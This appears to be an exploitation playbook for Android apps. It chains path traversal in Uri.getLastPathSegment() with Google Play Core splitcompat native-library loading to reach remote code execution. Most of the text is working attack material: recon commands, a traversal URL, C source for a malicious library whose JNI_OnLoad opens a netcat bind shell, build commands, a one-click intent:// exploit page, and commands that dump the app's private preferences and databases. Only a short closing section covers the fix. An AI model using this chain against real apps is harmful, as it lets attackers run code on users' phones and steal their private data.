# Android Path Traversal via `getLastPathSegment()` + Dynamic Code Loading (splitcompat) → RCE

## Overview

Android apps accepting HTTP/HTTPS intents and deriving filenames from `Uri.getLastPathSegment()` are vulnerable to path traversal when URL-encoded sequences (`..%2F`) bypass sanitization — `getLastPathSegment()` returns URL-decoded segment, resolving traversal at filesystem layer. Combined with Google Play Core's splitcompat dynamic code loading, attacker can write malicious native library to predictable path inside app's internal storage → RCE within app's process.

## Indicators

- App exports `Activity`/`Service` with `intent-filter` handling `http`/`https` schemes
- App uses `Uri.getLastPathSegment()` to derive filename for downloaded/saved file
- App integrates Google Play Core (`com.google.android.play.core`) creating `files/splitcompat/` directory
- One or more expected native libraries absent from fresh installs
- No sanitization of filename (no stripping of `/`, `\`, `..`) before constructing output path

## Exploitation

### 1. Identify Exported Component

```bash
aapt dump xmltree base.apk AndroidManifest.xml | grep -A 10 "intent-filter"
apktool d target.apk -o target_decoded/
grep -A 20 "intent-filter" target_decoded/AndroidManifest.xml
grep -i "exported" target_decoded/AndroidManifest.xml
```

### 2. Confirm `getLastPathSegment()` Usage

```bash
grep -r "getLastPathSegment" --include="*.java" decompiled_source/
grep -r "getOutputStream\|FileOutputStream\|openFileOutput" --include="*.java" decompiled_source/
```

### 3. Map splitcompat Directory

```bash
adb shell run-as com.example.targetapp ls -la files/splitcompat/
adb shell run-as com.example.targetapp find files/splitcompat -type d
adb shell run-as com.example.targetapp find files/splitcompat -name "*.so"
```

Typical structure:
```
files/splitcompat/
└── <numeric-id>/
    └── native-libraries/
        └── <ModuleName>.config.<abi>/
            └── lib<target>.so     ← absent = load will be attempted
```

`<numeric-id>` from `/proc/<pid>/maps` after first launch.

### 4. Construct Path Traversal URL

```
/x/x/x/x/x/..%2F..%2F..%2F..%2F..%2Fdata%2Fdata%2Fcom.example.targetapp%2Ffiles%2Fsplitcompat%2F<numeric-id>%2Fnative-libraries%2F<ModuleName>.config.arm64_v8a%2Flib<target>.so
```

`%2F` used instead of `/` so `getLastPathSegment()` decodes to `/`, resolving traversal at `FileOutputStream`.

### 5. Build Malicious Native Library

```c
#include <jni.h>
#include <stdlib.h>
#include <unistd.h>

JNIEXPORT jint JNI_OnLoad(JavaVM* vm, void* reserved) {
    if (fork() == 0) {
        system("toybox nc -p 6666 -L /system/bin/sh -l");
    }
    JNIEnv* env;
    vm->GetEnv(reinterpret_cast<void**>(&env), JNI_VERSION_1_6);
    return JNI_VERSION_1_6;
}
```

Compile:
```bash
$NDK/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android21-clang++ \
    -shared -fPIC -o lib<target>.so payload.cpp

readelf -d lib<target>.so | grep SONAME
nm -D lib<target>.so | grep JNI_OnLoad
```

### 6. Host Library and Build Exploit Page

```html
<html><body><script>
window.location.href="intent://target.example.com/x/x/x/x/x/..%2F..%2F..%2F..%2F..%2Fdata%2Fdata%2Fcom.example.targetapp%2Ffiles%2Fsplitcompat%2F<numeric-id>%2Fnative-libraries%2F<ModuleName>.config.arm64_v8a%2Flib<target>.so#Intent;scheme=http;type=application/*;package=com.example.targetapp;component=com.example.targetapp/.MainActivity;end";
</script></body></html>
```

## HTTP Examples

### Intent URI

```
intent://target.example.com/x/x/x/x/x/..%2F..%2F..%2F..%2F..%2Fdata%2Fdata%2F...
  #Intent;scheme=http;type=application/*;package=com.example.targetapp;
  component=com.example.targetapp/.MainActivity;end
```

### App's HTTP Request to Attacker Server

```
GET /x/x/x/x/x/..%2F..%2F...%2Flibexample_native.so HTTP/1.1
User-Agent: Dalvik/...
```

### File Written to Disk

```
/data/data/com.example.targetapp/files/splitcompat/1921819312/native-libraries/ExampleModule.config.arm64_v8a/libexample_native.so
```

## Validation

### CONFIRM

```bash
# Before: confirm target .so absent
adb shell run-as com.example.targetapp ls files/splitcompat/<id>/native-libraries/ExampleModule.config.arm64_v8a/

# After exploit page: verify file appeared
adb shell run-as com.example.targetapp ls -la files/splitcompat/<id>/native-libraries/ExampleModule.config.arm64_v8a/
adb shell run-as com.example.targetapp xxd files/splitcompat/.../libexample_native.so | head
# 7f 45 4c 46 = ELF magic
```

### EXPLOIT

```bash
nc -lvp 6666
# Trigger feature loading the module
id  # uid=<app-uid>(com.example.targetapp)
```

### POC

```bash
cat /data/data/com.example.targetapp/shared_prefs/*.xml
cat /data/data/com.example.targetapp/databases/*.db
```

## Key Takeaways

- **Root cause:** `Uri.getLastPathSegment()` URL-decodes final segment, converting `..%2F` to `../`. Fix: strip `[*/\\|?<>"]`, check `canonicalPath.startsWith()`.
- **Elevation via splitcompat:** Play Core stores native libs in predictable subdirs. Missing lib = load attempted on next feature use = arbitrary file write → guaranteed code execution.
- **One-click delivery:** `intent://` URI allows webpage to directly invoke exported app component.
- **Severity: P1 (RCE).** Arbitrary native code execution, full access to app's private data. One user interaction.
